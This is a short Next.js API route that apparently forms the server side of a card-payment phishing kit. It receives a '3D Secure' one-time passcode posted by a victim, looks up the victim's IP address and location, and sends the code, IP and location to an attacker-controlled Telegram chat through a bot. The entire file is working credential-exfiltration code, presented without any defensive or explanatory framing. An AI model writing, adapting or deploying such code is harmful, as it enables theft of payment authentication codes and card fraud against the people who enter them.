import { NextResponse } from "next/server"
import { headers } from "next/headers"

export async function POST(request: Request) {
  try {
    const { otp } = await request.json()

    // Get user IP address
    const headersList = await headers()
    const forwardedFor = headersList.get("x-forwarded-for")
    const realIp = headersList.get("x-real-ip")
    const userIp = forwardedFor?.split(",")[0].trim() || realIp || "Unknown"

    // Get geolocation data from IP
    let geoCity = "Unknown"
    let geoCountry = "Unknown"
    let countryCode = "Unknown"

    try {
      const geoResponse = await fetch(`https://ip-api.com/json/${userIp}?fields=city,country,countryCode,status`)
      if (geoResponse.ok) {
        const geoData = await geoResponse.json()
        if (geoData.status === "success") {
          geoCity = geoData.city && geoData.city.trim() ? geoData.city : "Unknown"
          geoCountry = geoData.country && geoData.country.trim() ? geoData.country : "Unknown"
          countryCode = geoData.countryCode || "Unknown"
        }
      }
    } catch (geoError) {
      console.error("[v0] Geolocation error:", geoError)
    }

    const botToken = process.env.TELEGRAM_BOT_TOKEN
    const chatId = process.env.TELEGRAM_CHAT_ID

    if (!botToken || !chatId) {
      return NextResponse.json({ error: "Telegram configuration missing" }, { status: 500 })
    }

    const message = `🔐 *3D Secure OTP Attempt*

*OTP Code:* \`${otp}\`
*IP Address:* \`${userIp}\`
📍 *City:* ${geoCity}
🌍 *Country:* ${geoCountry}
🔖 *Country Code:* ${countryCode}
*Timestamp:* ${new Date().toLocaleString()}`

    const telegramUrl = `https://api.telegram.org/bot${botToken}/sendMessage`

    const response = await fetch(telegramUrl, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
      },
      body: JSON.stringify({
        chat_id: chatId,
        text: message,
        parse_mode: "Markdown",
      }),
    })

    if (!response.ok) {
      throw new Error("Failed to send message to Telegram")
    }

    return NextResponse.json({ success: true })
  } catch (error) {
    console.error("Error sending OTP to Telegram:", error)
    return NextResponse.json({ error: "Failed to process OTP" }, { status: 500 })
  }
}
